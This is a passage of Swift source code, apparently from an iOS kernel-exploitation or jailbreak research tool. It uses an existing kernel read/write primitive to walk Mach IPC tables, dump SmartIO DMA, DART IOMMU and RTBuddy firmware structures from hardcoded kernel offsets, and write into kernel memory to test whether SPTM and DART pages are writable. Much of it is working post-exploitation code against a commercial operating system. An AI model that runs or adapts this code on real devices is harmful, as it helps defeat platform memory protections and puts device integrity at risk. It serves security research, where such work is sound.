                let mapped = ds_kread64(a &+ 0x18)
                let pf = ds_kread64(a &+ 0x20)
                let pages = pf & 0xffff_ffff
                let flags = (pf >> 32) & 0xffff_ffff
                let name = sptmCString(nameSp, sVirt: vBase, sPhys: pBase, sSize: linSize,
                                       kVirt: kGVirt, kPhys: kGPhys, kSize: kGSize,
                                       maxLen: 24) ?? "?"
                emit(String(format: "SPTM: PAPT[%02llu] name=%@ type=0x%llx start=0x%llx va=0x%llx pages=0x%llx flags=0x%llx",
                            i, name, typ, start, mapped, pages, flags))
                i += 1
            }
        } else {
            emit("SPTM: PAPT count out of range")
        }
        parkKRW()
        emit("SPTM: done")
    }

    /// B93 deliberate SPTM page-writability test. Writes a marker into an
    /// unused zero-filled 8-byte slot at offset +0x81dd0, in the same 16K page
    /// as the live UAT global pointer slot (+0x80dd0). A write-permission fault
    /// in the kernel (panic) proves the page is EL1 read-only; a matching
    /// readback proves the page (and therefore the UAT global pointer slot) is
    /// EL1-writable. Restores the original zero afterwards when writable.
    private func focusedSptmWriteTest(kernbase: UInt64) {
        emit("SPTMW: start")
        guard laramgr.shared.dsready else { emit("SPTMW: KRW not ready"); return }
        parkKRW()
        guard kernbase != 0 else { emit("SPTMW: zero kernbase"); return }
        let sptm = kernbase &- 0x2000_0000
        emit(String(format: "SPTMW: kernbase=0x%llx base=0x%llx", kernbase, sptm))
        guard ds_isvalid(sptm), (sptm & 7) == 0 else {
            emit("SPTMW: base invalid guard")
            return
        }
        let magic = ds_kread64(sptm)
        guard (magic & 0xffff_ffff) == 0xfeed_facf else {
            emit("SPTMW: Mach-O magic mismatch")
            emit("SPTMW: done")
            return
        }
        let scratch = sptm &+ SPTM.offScratch
        let gSlotAddr = sptm &+ SPTM.offGSlot
        guard ds_isvalid(scratch), (scratch & 7) == 0 else {
            emit("SPTMW: scratch invalid guard")
            return
        }
        let orig = ds_kread64(scratch)
        let o1 = ds_kread64(scratch &+ 8)
        let o2 = ds_kread64(scratch &+ 0x10)
        let o3 = ds_kread64(scratch &+ 0x18)
        let samePage = (scratch & ~UInt64(0x3fff)) == (gSlotAddr & ~UInt64(0x3fff))
        emit(String(format: "SPTMW: scratch=0x%llx Gslot=0x%llx same16K=%@",
                    scratch, gSlotAddr, samePage ? "YES" : "NO"))
        emit(String(format: "SPTMW: orig20=%016llx %016llx %016llx %016llx",
                    orig, o1, o2, o3))
        let marker = SPTM.rwMarker
        emit(String(format: "SPTMW: writing marker=0x%016llx (panic here => EL1 RO page)",
                    marker))
        ds_kwrite64(scratch, marker)
        emit("SPTMW: write returned")
        let rb = ds_kread64(scratch)
        let stuck = (rb == marker)
        emit(String(format: "SPTMW: readback=0x%016llx match=%@",
                    rb, stuck ? "YES" : "NO"))
        if stuck {
            emit("SPTMW: VERDICT WRITABLE (SPTM data page is EL1 RW)")
        } else {
            emit("SPTMW: VERDICT NOT-WRITTEN (shadowed or ignored)")
        }
        emit(String(format: "SPTMW: restoring orig=0x%016llx", orig))
        ds_kwrite64(scratch, orig)
        let restored = ds_kread64(scratch)
        emit(String(format: "SPTMW: restore readback=0x%016llx ok=%@",
                    restored, restored == orig ? "YES" : "NO"))
        let gSlot = ds_kread64(gSlotAddr)
        emit(String(format: "SPTMW: G_slot=0x%016llx", gSlot))
        parkKRW()
        emit("SPTMW: done")
    }

    /// Read-only dump of AppleSmartIODMAController (sio-dma): object head,
    /// the +0x98 channel array used by startDMACommand, and the 0x48-byte
    /// command slots at +0x1848 (fields set by FUN_9800b38).
    private func focusedSioDma() {
        emit("SDMA: start")
        guard laramgr.shared.dsready else { emit("SDMA: KRW not ready"); return }
        parkKRW()
        guard loadIOKit() else { emit("SDMA: no IOKit"); return }
        let task = ds_get_our_task()
        guard ds_isvalid(task), plausibleHeapVA(task) else {
            emit("SDMA: bad task")
            return
        }
        let space = ds_kreadptr(task &+ IPC.taskItkSpace)
        guard space != 0, ds_isvalid(space), plausibleHeapVA(space),
              let table = ipcTable(space: space) else {
            emit("SDMA: no ipc space/table")
            return
        }
        var held: [UInt32] = []
        defer {
            for h in held { _ = ioObjectRelease?(h) }
            parkKRW()
        }
        let d = resolveMatched("AppleSmartIODMAController", pathNeedle: "sio-dma",
                               table: table, label: "SDMA", held: &held)
        guard let obj = validateNode(d.node, port: d.port, label: "SDMA") else {
            emit("SDMA: node rejected")
            return
        }
        emit(String(format: "SDMA: obj=0x%llx vp=0x%llx", obj, ds_kreadptr(obj)))
        safeWords(obj, 0x60, label: "SDMA head")
        safeWords(obj &+ 0x90, 0x30, label: "SDMA +0x90")
        safeWords(obj &+ 0x1800, 0x80, label: "SDMA +0x1800")
        var i = 0
        while i < 4 {
            let base = obj &+ 0x1848 &+ UInt64(i) &* 0x48
            safeWords(base, 0x48, label: "SDMA slot\(i)")
            let ch = safeKread(obj &+ 0x98 &+ UInt64(i) &* 0x10) ?? 0
            emit(String(format: "SDMA: ch%d +0x98[%d]=0x%llx", i, i, ch))
            i += 1
        }
        emit("SDMA: done")
    }

    /// Open AppleSmartIOUserClient and enumerate a few selectors. Purely
    /// diagnostic: no DMA, no memory writes. If IOServiceOpen is denied, the
    /// entitlement gate did not take effect on this install.
    private func userClientProbe() {
        emit("UC: start")
        guard loadIOKit(), let open = ioServiceOpen,
              let call = ioConnectCallScalarMethod,
              let close = ioServiceClose else {
            emit("UC: IOKit symbols missing")
            return
        }
        guard let m = "AppleSmartIO".withCString({ ioServiceMatching?($0) }),
              let get = ioServiceGetMatchingServices else {
            emit("UC: no IOServiceMatching")
            return
        }
        var iter: UInt32 = 0
        guard get(0, m, &iter) == 0 else { emit("UC: iterator failed"); return }
        var svc: UInt32 = 0
        while true {
            let s = ioIteratorNext?(iter) ?? 0
            if s == 0 { break }
            if svc == 0, ioPath(s).contains("AppleSmartIO") {
                svc = s
            } else {
                _ = ioObjectRelease?(s)
            }
        }
        _ = ioObjectRelease?(iter)
        guard svc != 0 else { emit("UC: no AppleSmartIO service"); return }
        emit(String(format: "UC: svc=0x%x path=%@", svc, ioPath(svc)))

        var conn: UInt32 = 0
        var opened = false
        for t in 0..<4 {
            var c: UInt32 = 0
            let kr = open(svc, mach_task_self_, UInt32(t), &c)
            emit(String(format: "UC: open type=%d kr=0x%x conn=0x%x",
                        t, UInt32(bitPattern: kr), c))
            if kr == 0 { conn = c; opened = true; break }
        }
        if opened, conn != 0 {
            var out = [UInt64](repeating: 0, count: 8)
            for sel in 0..<12 {
                var cnt: UInt32 = 8
                let kr = call(conn, UInt32(sel), nil, 0, &out, &cnt)
                emit(String(format: "UC: sel %d kr=0x%x cnt=%u o0=0x%llx o1=0x%llx",
                            sel, UInt32(bitPattern: kr), cnt, out[0], out[1]))
            }
            _ = close(conn)
        }
        _ = ioObjectRelease?(svc)
        emit("UC: done")
    }

    private func focusedDART() {
        emit("DARTF: start")
        guard laramgr.shared.dsready else { emit("DARTF: KRW not ready"); return }
        parkKRW()
        guard loadIOKit() else { emit("DARTF: no IOKit"); return }
        let slide = ds_get_kernel_slide()
        let task = ds_get_our_task()
        guard ds_isvalid(task), plausibleHeapVA(task) else {
            emit("DARTF: bad task")
            return
        }
        let space = ds_kreadptr(task &+ IPC.taskItkSpace)
        guard space != 0, ds_isvalid(space), plausibleHeapVA(space),
              let table = ipcTable(space: space) else {
            emit("DARTF: no ipc space/table")
            return
        }
        var held: [UInt32] = []
        defer {
            for h in held { _ = ioObjectRelease?(h) }
            parkKRW()
        }
        let d = resolveMatched("AppleT8110DART", pathNeedle: "dart-sio",
                               table: table, label: "DART", held: &held)
        guard let obj = validateNode(d.node, port: d.port, label: "DART") else {
            emit("DARTF: node rejected")
            return
        }
        let vp = ds_kreadptr(obj)
        let expected = 0xffff_fff0_07d6_2c18 &+ slide
        emit(String(format: "DARTF: obj=0x%llx vp=0x%llx expected=0x%llx %@",
                    obj, vp, expected, vp == expected ? "MATCH" : "no-match"))
        let n9b0 = safeKread32(obj &+ 0x9b0) ?? 0
        let ninst = safeKread32(obj &+ 0x9b4) ?? 0
        let npages = safeKread32(obj &+ 0x9b8) ?? 0
        let n9bc = safeKread32(obj &+ 0x9bc) ?? 0
        let n9c0 = safeKread32(obj &+ 0x9c0) ?? 0
        let n9c4 = safeKread32(obj &+ 0x9c4) ?? 0
        let arrRaw = ds_kread64(obj &+ 0xc98)
        let arr = ds_kreadptr(obj &+ 0xc98)
        emit(String(format: "DARTF: 9b0=0x%x 9b4=0x%x 9b8=0x%x 9bc=0x%x 9c0=0x%x 9c4=0x%x",
                    n9b0, ninst, npages, n9bc, n9c0, n9c4))
        emit(String(format: "DARTF: arr_raw=0x%llx arr=0x%llx", arrRaw, arr))
        let nLow = ninst & 0xffff
        let nHigh = ninst >> 16
        emit(String(format: "DARTF: ninst32=0x%x low16=%u high16=0x%x",
                    ninst, nLow, nHigh))
        guard vp == expected else {
            emit("DARTF: identity mismatch -> no write")
            return
        }
        var n = ninst
        if n == 0 || n > 64 { n = nLow }
        guard n > 0, n <= 64, arr != 0, ds_isvalid(arr),
              zoneVA(arr) || kernelStatic(arr) else {
            emit("DARTF: implausible count/array -> no write")
            return
        }
        var i = 0
        while i < Int(min(n, 4)) {
            let base = arr &+ UInt64(i) &* 0x20
            let ptRaw = ds_kread64(base &+ 0x10)
            let pt = ds_kreadptr(base &+ 0x10)
            let f0 = ds_kread64(base)
            let f8 = ds_kread64(base &+ 8)
            let f18 = ds_kread64(base &+ 0x18)
            emit(String(format: "DARTF: i%d +0=0x%llx +8=0x%llx pt_raw=0x%llx pt=0x%llx +18=0x%llx",
                        i, f0, f8, ptRaw, pt, f18))
            i += 1
        }

        let allocRaw = ds_kread64(obj &+ 0xc50)
        let alloc = ds_kreadptr(obj &+ 0xc50)
        let avp = alloc != 0 ? ds_kreadptr(alloc) : 0
        emit(String(format: "DARTF: alloc_raw=0x%llx alloc=0x%llx avp=0x%llx",
                    allocRaw, alloc, avp))
        guard alloc != 0, ds_isvalid(alloc),
              zoneVA(alloc) || kernelStatic(alloc) else {
            emit("DARTF: no allocator -> no write")
            return
        }
        var sid = 0
        var wrote = false
        while sid < 4 {
            let stRaw = ds_kread64(alloc &+ 0x1e0 &+ UInt64(sid) &* 8)
            let st = ds_kreadptr(alloc &+ 0x1e0 &+ UInt64(sid) &* 8)
            emit(String(format: "DARTF: sid%d state_raw=0x%llx state=0x%llx",
                        sid, stRaw, st))
            if st != 0, ds_isvalid(st), zoneVA(st) || kernelStatic(st) {
                safeWords(st, 0x30, label: "DARTF sid\(sid) state")
                if !wrote {
                    let pte0 = safeKread(st) ?? 0
                    emit(String(format: "DARTF: sid%d pte0=0x%llx (noop write)", sid, pte0))
                    ds_kwrite64(st, pte0)
                    let back = safeKread(st) ?? 0
                    emit(String(format: "DARTF: sid%d readback=0x%llx %@",
                                sid, back, back == pte0 ? "STABLE" : "REVERTED"))
                    wrote = true
                }
            }
            sid += 1
        }
        if !wrote { emit("DARTF: no per-SID table state -> no write") }
    }

    private func focusedFirmware() {
        emit("FWFOCUS: start")
        guard laramgr.shared.dsready else { emit("FWFOCUS: KRW not ready"); return }
        parkKRW()
        guard loadIOKit() else { emit("FWFOCUS: no IOKit"); return }
        let slide = ds_get_kernel_slide()
        let task = ds_get_our_task()
        guard ds_isvalid(task), plausibleHeapVA(task) else {
            emit("FWFOCUS: bad task")
            return
        }
        let space = ds_kreadptr(task &+ IPC.taskItkSpace)
        guard space != 0, ds_isvalid(space), plausibleHeapVA(space),
              let table = ipcTable(space: space) else {
            emit("FWFOCUS: no ipc space/table")
            return
        }
        var held: [UInt32] = []
        defer {
            for h in held { _ = ioObjectRelease?(h) }
            parkKRW()
        }

        let buddy = resolveMatched("RTBuddy", pathNeedle: "RTBuddy(SIO)",
                                   table: table, label: "RTBuddySIO", held: &held)
        guard let bObj = validateNode(buddy.node, port: buddy.port,
                                      label: "RTBuddySIO") else {
            emit("FWFOCUS: node rejected")
            return
        }
        let fw = ds_kreadptr(bObj &+ 0x21e0)
        emit(String(format: "FWFOCUS: RTBuddy=0x%llx +0x21e0=0x%llx", bObj, fw))
        guard fw != 0, zoneVA(fw), (fw & 7) == 0 else {
            emit("FWFOCUS: no firmware object")
            return
        }
        let fwVp = ds_kreadptr(fw)
        guard kernelStatic(fwVp) else {
            emit("FWFOCUS: fw vptr not static")
            return
        }
        let arr = ds_kreadptr(fw &+ 0xa0)
        guard arr != 0, ds_isvalid(arr), zoneVA(arr) || kernelStatic(arr) else {
            emit("FWFOCUS: no segment array")
            return
        }
        let count = safeKread32(arr &+ 0x14) ?? 0
        let elems = ds_kreadptr(arr &+ 0x20)
        emit(String(format: "FWFOCUS: arr=0x%llx count=%u elems=0x%llx",
                    arr, count, elems))
        guard count > 0, count <= 8, elems != 0, ds_isvalid(elems),
              zoneVA(elems) || kernelStatic(elems) else { return }

        var segs: [(pa: UInt64, size: UInt64, iop: UInt64)] = []
        var i: UInt32 = 0
        while i < count {
            let seg = ds_kreadptr(elems &+ UInt64(i) &* 8)
            if seg != 0, ds_isvalid(seg), zoneVA(seg) || kernelStatic(seg) {
                let pa = ds_kread64(seg &+ 0x18)
                let size = ds_kread64(seg &+ 0x30)
                let iop = ds_kread64(seg &+ 0x28)
                emit(String(format: "FWSEG i%u pa=0x%llx size=0x%llx iop=0x%llx",
                            i, pa, size, iop))
                if pa != 0, size > 0 { segs.append((pa, size, iop)) }
            }
            i += 1
        }

        // boot_args -> gVirtBase / gPhysBase / gPhysSize (arm_vm_init).
        let vb = safeKread(0xffff_fff0_07a7_8c68 &+ slide) ?? 0
        let pb = safeKread(0xffff_fff0_07aa_99f0 &+ slide) ?? 0
        let ps = safeKread(0xffff_fff0_07aa_99f8 &+ slide) ?? 0
        emit(String(format: "PHYSBASE gVirtBase=0x%llx gPhysBase=0x%llx gPhysSize=0x%llx",
                    vb, pb, ps))
        guard vb != 0, pb != 0, ps > 0x1000_0000, ps < 0x10_0000_0000,
              (pb & 0x3fff) == 0, (vb & 0x3fff) == 0 else {
            emit("PHYSBASE: implausible values, refusing")
            return
        }
        guard !segs.isEmpty else { emit("FWFOCUS: no segments"); return }

        for (pa, size, iop) in segs {
            if pa >= pb, pa < pb &+ ps {
                let va = vb &+ (pa &- pb)
                emit(String(format: "LINEAR pa=0x%llx size=0x%llx inside=YES va=0x%llx",
                            pa, size, va))
                if iop == 0 {
                    fwBytes(va, Self.fwTextHead, "TEXT0")
                }
                if iop == 0x1c000 {
                    fwBytes(va, Self.fwDataHead, "DATA0")
                }
                if iop <= 0x1b46d, 0x1b46d < iop &+ size {
                    fwBytes(va &+ (0x1b46d &- iop), Self.fwSignature, "SIG")
                }
            } else {
                emit(String(format: "LINEAR pa=0x%llx size=0x%llx inside=NO (gPhysBase..+gPhysSize)",
                            pa, size))
            }
        }
    }

    private static let fwTextHead: [UInt8] = [
        0x81, 0x00, 0x00, 0x14, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ]
    private static let fwSignature: [UInt8] = [
        0x4d, 0x4d, 0x55, 0x20, 0x6f, 0x75, 0x74, 0x20,
        0x6f, 0x66, 0x20, 0x74, 0x61, 0x62, 0x6c, 0x65,
        0x73, 0x3a, 0x20, 0x25, 0x7a, 0x75, 0x2c, 0x25,
        0x7a, 0x75, 0x00, 0x4d, 0x4d, 0x55, 0x20, 0x70,
    ]
    private static let fwDataHead: [UInt8] = [
        0x4c, 0x3d, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x84, 0x83, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x2c, 0x88, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
        0x40, 0x8d, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00,
    ]

    /// Read up to 32 bytes through the guarded qword reader and compare with
    /// an expected byte string from the firmware file. One line per call.
    private func fwBytes(_ addr: UInt64, _ want: [UInt8], _ label: String) {
        let aligned = addr & ~UInt64(7)
        let skip = Int(addr &- aligned)
        let need = skip + want.count
        var bytes: [UInt8] = []
        var off = 0
        while off < need {
            guard let q = safeKread(aligned &+ UInt64(off)) else {
                emit("FWBYTES \(label): unreadable")
                return
            }
            for b in 0..<8 { bytes.append(UInt8((q >> (8 * b)) & 0xff)) }
            off += 8
        }
        let slice = Array(bytes[skip..<min(need, bytes.count)])
        let hex = slice.map { String(format: "%02x", $0) }.joined()
        emit("FWBYTES \(label) = \(hex) \(slice == want ? "MATCH" : "no-match")")
    }

    private func ipcPortDiagnose(limit: Int) {
        // Every matched io_service_t is held until the end: releasing one lets
        // the kernel recycle its Mach name, which was B50's "same port" bug
        // and produced the zero/aliased nodes in the B66 step logs.
        var held: [UInt32] = []
        // Guarantee the ICMPv6 KRW socket is parked before every return path,
        // including the early aborts.
        defer {
            for h in held { _ = ioObjectRelease?(h) }
            parkKRW()
        }
        emit("IPC DIAG: read-only, no autda; limit=\(limit)")
        guard loadIOKit() else { emit("IPC DIAG: no IOKit"); return }
        let slide = ds_get_kernel_slide()
        let task = ds_get_our_task()
        emit(String(format: "IPC DIAG: task=0x%llx slide=0x%llx", task, slide))
        guard ds_isvalid(task), plausibleHeapVA(task) else {
            emit("IPC DIAG: task pointer rejected")
            return
        }

        let rawSlot = ds_kread64(task &+ IPC.taskItkSpace)
        let slot = ds_kreadptr(task &+ IPC.taskItkSpace)
        emit(String(format: "IPC DIAG: task+0x310 raw=0x%llx ptr=0x%llx", rawSlot, slot))

        let candidates = ipcSpaceScan(task: task)
        emit("IPC DIAG: candidates=\(candidates.count)")
        let space: UInt64
        if let c = candidates.first {
            space = c
        } else if ds_isvalid(slot), plausibleHeapVA(slot) {
            emit("IPC DIAG: no verified candidate; using task+0x310")
            space = slot
        } else {
            emit("IPC DIAG: no ipc_space")
            return
        }
        emit(String(format: "IPC DIAG: space=0x%llx (equals task+0x310: %@)",
                    space, space == slot ? "yes" : "no"))
        guard let table = ipcTable(space: space) else { return }

        // Self-test: mach_task_self() must resolve to a port whose kobject is
        // this task. If it does not, the IPC chain is wrong and we must not
        // touch any SIO/DART object.
        let selfName = mach_task_self_
        emit(String(format: "IPC DIAG: mach_task_self=0x%x", selfName))
        guard let selfPort = ipcPortLookup(selfName, table: table.base,
                                           size: table.size, label: "task-self") else {
            emit("IPC DIAG: SELF-TEST lookup failed - aborting")
            return
        }
        let selfKobj = ipcPortInspect(selfPort, label: "task-self", expectedVTable: 0)
        let selfOk = selfKobj == task
        emit("IPC DIAG: SELF-TEST kobj==task: \(selfOk ? "YES" : "NO")")
        guard selfOk else {
            emit("IPC DIAG: ABORT (IPC chain untrusted; no autda attempted)")
            return
        }

        if limit <= 1 {
            emit("STEP: S1 done (IPC + self-test)")
            return
        }

        var smartPort: UInt64 = 0
        var dartPort: UInt64 = 0
        var ascPort: UInt64 = 0
        var smartKobj: UInt64 = 0
        var dartKobj: UInt64 = 0
        var ascKobj: UInt64 = 0

        // MARK: - S2a: service port resolution only.
        // Resolution reads the ipc_space table and the ipc_port objects. The
        // kobject (0x28-byte hash node) is NOT dereferenced in this step.
        if let m = "AppleSmartIO".withCString({ ioServiceMatching?($0) }),
           let getServices = ioServiceGetMatchingServices {
            var iter: UInt32 = 0
            if getServices(0, m, &iter) == 0 {
                var seen = 0
                while seen < 8 {
                    let svc = ioIteratorNext?(iter) ?? 0
                    if svc == 0 { break }
                    seen += 1
                    let path = ioPath(svc)
                    emit(String(format: "SIO: svc=0x%x path=%@", svc, path))
                    if path.contains("AppleSmartIO"), smartPort == 0,
                       let p = ipcPortLookup(svc, table: table.base,
                                             size: table.size, label: "SmartIO") {
                        smartPort = p
                        held.append(svc)      // keep alive: stop name reuse
                        smartKobj = ipcPortInspect(p, label: "SmartIO",
                                                   expectedVTable: 0xffff_fff0_07d5_92d0 &+ slide,
                                                   deep: false)
                    } else {
                        _ = ioObjectRelease?(svc)
                    }
                }
                _ = ioObjectRelease?(iter)
            }
        }

        if let m = "AppleT8110DART".withCString({ ioServiceMatching?($0) }),
           let getServices = ioServiceGetMatchingServices {
            var iter: UInt32 = 0
            if getServices(0, m, &iter) == 0 {
                var seen = 0
                while seen < 32 {
                    let svc = ioIteratorNext?(iter) ?? 0
                    if svc == 0 { break }
                    seen += 1
                    let path = ioPath(svc)
                    var keep = false
                    if path.contains("dart-sio"), dartPort == 0 {
                        emit(String(format: "DART: svc=0x%x path=%@", svc, path))
                        if let p = ipcPortLookup(svc, table: table.base,
                                                 size: table.size, label: "DART") {
                            dartPort = p
                            dartKobj = ipcPortInspect(p, label: "DART",
                                                      expectedVTable: 0xffff_fff0_07d6_32d8 &+ slide,
                                                      deep: false)
                            keep = dartKobj != 0
                        }
                    }
                    if keep {
                        held.append(svc)
                    } else {
                        _ = ioObjectRelease?(svc)
                    }
                }
                _ = ioObjectRelease?(iter)
            }
        }

        if let fromPath = ioRegistryEntryFromPath {
            let path = "IOService:/AppleARMPE/arm-io@10F00000/AppleT812xIO/sio@36400000/AppleASCWrapV6"
            let entry = path.withCString { fromPath(0, $0) }
            emit(String(format: "ASC: entry=0x%x", entry))
            if entry != 0 {
                if let p = ipcPortLookup(entry, table: table.base,
                                         size: table.size, label: "ASC") {
                    ascPort = p
                    ascKobj = ipcPortInspect(p, label: "ASC",
                                             expectedVTable: 0xffff_fff0_07b3_2aa0 &+ slide,
                                             deep: false)
                    if ascKobj != 0 {
                        held.append(entry)
                    } else {
                        _ = ioObjectRelease?(entry)
                    }
                } else {
                    _ = ioObjectRelease?(entry)
                }
            }
        }

        emit(String(format: "IPC DIAG: SmartIO=0x%llx DART=0x%llx ASC=0x%llx same=%@",
                    smartPort, dartPort, ascPort,
                    (smartPort != 0 && smartPort == dartPort) ? "YES" : "no"))

        if limit <= 2 {
            parkKRW()
            emit("STEP: S2a done (ports only; kobject not dereferenced)")
            return
        }

        // MARK: - S2b: C2 object dumps.
        // Dereference the anchored 0x28 hash node to its object. The node is
        // validated first: vptr must be the Ghidra-proved hash-node vtable
        // 0xfffffff007ab8c48, +0x18 must be the resolved port, and +0x20 must
        // be a plausible heap object. Only then is +0x20 treated as an
        // IOService.
        emit("C2: begin object binding (S2b)")
        smartKobj = inspectKobject(smartKobj, label: "SmartIO")
        dartKobj = inspectKobject(dartKobj, label: "DART")
        ascKobj = inspectKobject(ascKobj, label: "ASC")

        emit("C2C: node -> object (+0x20), validated")
        let smartObj = validateNode(smartKobj, port: smartPort, label: "SmartIO")
        let dartObj = validateNode(dartKobj, port: dartPort, label: "DART")
        let ascObj = validateNode(ascKobj, port: ascPort, label: "ASC")

        // The other matched services of the same stack.
        let buddy = resolveMatched("RTBuddy", pathNeedle: "RTBuddy(SIO)",
                                   table: table, label: "RTBuddySIO", held: &held)
        let a7nub = resolveMatched("AppleA7IOPNub", pathNeedle: "iop-sio-nub",
                                   table: table, label: "A7IOPNub", held: &held)
        let sioep = resolveMatched("RTBuddyEndpointService",
                                   pathNeedle: "SIOEndpoint1",
                                   table: table, label: "SIOEndpoint1", held: &held)
        let buddyObj = validateNode(buddy.node, port: buddy.port, label: "RTBuddySIO")
        let a7nubObj = validateNode(a7nub.node, port: a7nub.port, label: "A7IOPNub")
        let sioepObj = validateNode(sioep.node, port: sioep.port, label: "SIOEndpoint1")

        if limit <= 3 {
            parkKRW()
            emit("STEP: S2b done (validated node + object dumps; nothing followed)")
            return
        }

        // MARK: - S2c: ASCREG / DART fields.
        // Read only a validated object's known ivars. +0x100 is printed as a
        // value and NEVER dereferenced: B55 proved it is the mapped register
        // window, and a normal kread of that MMIO VA is an LLC bus error.
        // No node fallback: a 0x28 hash node has no driver ivars, and reading
        // node+0x100 only samples a slab neighbour.
        let ascPtr = ascObj ?? 0
        if ascPtr != 0, ds_isvalid(ascPtr), plausibleHeapVA(ascPtr) {
            let regs = ds_kreadptr(ascPtr &+ IPC.ascRegsOff)
            emit(String(format: "ASCREG: obj=0x%llx +0x100=0x%llx (register window, not dereferenced)",
                        ascPtr, regs))
        } else {
            emit("ASCREG: no validated ASC object; skipped (no node fallback)")
        }

        let dartPtr = dartObj ?? 0
        if dartPtr != 0, ds_isvalid(dartPtr), plausibleHeapVA(dartPtr) {
            let ninst = safeKread32(dartPtr &+ IPC.dartNinstOff) ?? 0
            let arrRaw = ds_kread64(dartPtr &+ IPC.dartArrOff)
            let arr = ds_kreadptr(dartPtr &+ IPC.dartArrOff)
            emit(String(format: "DART: obj=0x%llx ninst=0x%x arr_raw=0x%llx arr=0x%llx",
                        dartPtr, ninst, arrRaw, arr))
            if ninst > 0, ninst <= 32, plausibleHeapVA(arr) {
                var i = 0
                while i < Int(ninst), i < 8 {
                    let base = arr &+ UInt64(i) &* IPC.dartInstStride
                    let ptRaw = ds_kread64(base &+ IPC.dartInstPTOff)
                    let pt = ds_kreadptr(base &+ IPC.dartInstPTOff)
                    emit(String(format: "DART i%d pt_raw=0x%llx pt=0x%llx",
                                i, ptRaw, pt))
                    i += 1
                }
            }
        } else {
            emit("DART: no validated DART object; skipped (no node fallback)")
        }

        if limit <= 4 {
            parkKRW()
            emit("STEP: S2c done (ASC +0x100 / DART fields)")
            return
        }

        // MARK: - S3: known-field reads + the RTBuddy firmware anchor.
        // No arbitrary pointer chasing and no +0x100 reads: B55 proved +0x100
        // is a register window on these objects, and a normal kread of an MMIO
        // VA is an LLC bus error (the B64/B65/B67 panic class).
        emit(String(format: "C2D: objects smart=0x%llx buddy=0x%llx a7=0x%llx ep=0x%llx",
                    smartObj ?? 0, buddyObj ?? 0, a7nubObj ?? 0, sioepObj ?? 0))

        let smartPtr = smartObj ?? 0
        if smartPtr != 0 {
            for off in [UInt64(0x90), 0x98, 0xa0, 0xa8] {
                let raw = ds_kread64(smartPtr &+ off)
                let ptr = ds_kreadptr(smartPtr &+ off)
                emit(String(format: "SIO OBJ+0x%llx raw=0x%llx ptr=0x%llx",
                            off, raw, ptr))
            }
        }

        // Static anchor (RTBuddy::_loadFirmwareGated): RTBuddy+0x21e0 holds the
        // RTBuddyFirmware*. Read only on the validated RTBuddy(SIO) object.
        if let bObj = buddyObj {
            let fw = ds_kreadptr(bObj &+ 0x21e0)
            emit(String(format: "FWANCHOR: RTBuddySIO obj=0x%llx +0x21e0=0x%llx",
                        bObj, fw))
            if fw != 0, zoneVA(fw) {
                let fwVp = ds_kreadptr(fw)
                let arr = ds_kreadptr(fw &+ 0xa0)
                emit(String(format: "FWANCHOR: fw vp=0x%llx +0xa0=0x%llx",
                            fwVp, arr))
                if kernelStatic(fwVp) {
                    for off in [UInt64(0x28), 0x88, 0x98, 0xa8] {
                        let raw = ds_kread64(fw &+ off)
                        let ptr = ds_kreadptr(fw &+ off)
                        emit(String(format: "FWANCHOR: fw+0x%llx raw=0x%llx ptr=0x%llx",
                                    off, raw, ptr))
                        if off == 0x98, ptr != 0, ds_isvalid(ptr),
                           zoneVA(ptr) || kernelStatic(ptr) {
                            safeWords(ptr, 0xe8, label: "FWDESC")
                        }
                        if off == 0xa8, ptr != 0, ds_isvalid(ptr),
                           zoneVA(ptr) || kernelStatic(ptr) {
                            safeWords(ptr, 0x60, label: "FWBASE")
                        }
                    }
                    firmwareArray(fw, label: "RTBuddySIO")
                    firmwareMaps(fw, label: "RTBuddySIO")
                } else {
                    emit("FWANCHOR: fw vptr is not a static kernel pointer -> refuse")
                }
            } else {
                emit("FWANCHOR: +0x21e0 is not a plausible zone pointer")
            }
        }

        parkKRW()
        emit("IPC DIAG: done")
    }

    /// Firmware/OSObject allocations live in the zalloc/GEN ranges, never in
    /// kernel text/data. Used to reject garbage in an ivar before following it.
    private func zoneVA(_ v: UInt64) -> Bool {
        v >= 0xffff_ffd8_0000_0000 && v < 0xffff_fff0_0000_0000 && (v & 0x7) == 0
    }

    /// An OSObject vptr is a PAC-stripped pointer into kernel __DATA_CONST/
    /// __TEXT (slid), i.e. 0xfffffff0_xxxx_xxxx .. 0xfffffff3_xxxx_xxxx here.
    private func kernelStatic(_ v: UInt64) -> Bool {
        v >= 0xffff_fff0_0000_0000 && v < 0xffff_fff4_0000_0000
    }

    private func smartIOPortKobjectFind() {
        emit("KO: start")
        guard loadIOKit() else { emit("KO: no IOKit"); return }
        let slide = ds_get_kernel_slide()
        let expected: [(String, UInt64)] = [
            ("AppleSmartIO",  0xffff_fff0_07d5_92d0 &+ slide),
            ("AppleT8110DART", 0xffff_fff0_07d6_32d8 &+ slide),
            ("AppleASCWrapV6", 0xffff_fff0_07b3_2aa0 &+ slide),
            ("ASCWrapV6SISP",  0xffff_fff0_07b3_3300 &+ slide),
        ]
        let names = ["AppleSmartIO", "AppleT8110DART"]
        for name in names {
            guard let m = name.withCString({ ioServiceMatching?($0) }),
                  let getServices = ioServiceGetMatchingServices else { continue }
            var iter: UInt32 = 0
            guard getServices(0, m, &iter) == 0 else { continue }
            var seen = 0
            var scannedSio = false
            while seen < 32 && !scannedSio {
                let svc = ioIteratorNext?(iter) ?? 0
                if svc == 0 { break }
                seen += 1
                var pathBuf = [CChar](repeating: 0, count: 512)
                _ = "IOService".withCString { plane in
                    ioRegistryEntryGetPath?(svc, plane, &pathBuf)
                }
                let path = pathBuf.withUnsafeBufferPointer { String(cString: $0.baseAddress!) }
                if name == "AppleT8110DART" && !path.contains("dart-sio") {
                    _ = ioObjectRelease?(svc)
                    continue
                }
                let port = task_get_ipc_port_object(ds_get_our_task(), svc)
                emit(String(format: "KO: %@ port=0x%llx path=%@", name, port, path))
                if plausibleKernelVA(port) {
                    for off in stride(from: UInt64(0x40), through: 0x600, by: 8) {
                        let raw = kread64(port &+ off)
                        let cands = [ds_kreadptr(port &+ off), canonicalize(raw)]
